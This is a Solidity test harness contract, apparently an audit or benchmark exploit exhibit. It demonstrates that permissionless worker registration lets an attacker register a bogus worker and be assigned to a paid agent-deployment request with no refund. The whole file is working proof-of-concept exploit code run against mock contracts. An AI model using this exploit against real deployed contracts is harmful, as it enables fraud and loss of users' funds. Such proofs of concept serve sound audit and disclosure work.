// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xB0B);
        uint256 cost = 1e6;
        uint256 mintAmount = 1e18;

        // Normal deployment configuration: accept mockToken and set a dust create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        address feeWallet = blueprint.feeCollectionWalletAddress();
        mockToken.mint(attacker, mintAmount);

        bytes32 pid = keccak256("L02-fake-worker-dust");
        string memory proposal = "base64Proposal";
        string memory serverURL = "server";

        vm.startPrank(attacker);

        // Attacker registers as a worker with a bogus public key.
        blueprint.setWorkerPublicKey(bytes("fake-worker-public-key"));

        mockToken.approve(address(blueprint), cost);

        uint256 attackerBefore = mockToken.balanceOf(attacker);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        bytes32 requestID = blueprint.createAgentWithToken(
            pid, proposal, attacker, serverURL, address(mockToken)
        );

        vm.stopPrank();

        // Confirm attacker is in the public worker list.
        address[] memory workers = blueprint.getWorkerAddresses();
        bool found;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) {
                found = true;
                break;
            }
        }
        require(found, "attacker not registered as worker");

        // Confirm the bogus worker was assigned to the paid deployment request.
        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        require(deployWorker == attacker, "bogus worker not assigned");

        // Confirm the victim/attacker proxy paid and fee wallet received tokens.
        uint256 attackerAfter = mockToken.balanceOf(attacker);
        uint256 feeAfter = mockToken.balanceOf(feeWallet);
        require(attackerAfter == attackerBefore - cost, "attacker did not lose tokens");
        require(feeAfter == feeBefore + cost, "fee wallet did not receive tokens");

        _impact("victim_loss", cost);
        _impact("funds_at_risk", cost);
        _impact("locked_amount", cost);

        emit log_named_string(
            "broken_invariant",
            "permissionless worker registration lets a bogus worker be assigned to a paid deployment request with no refund"
        );
    }
}
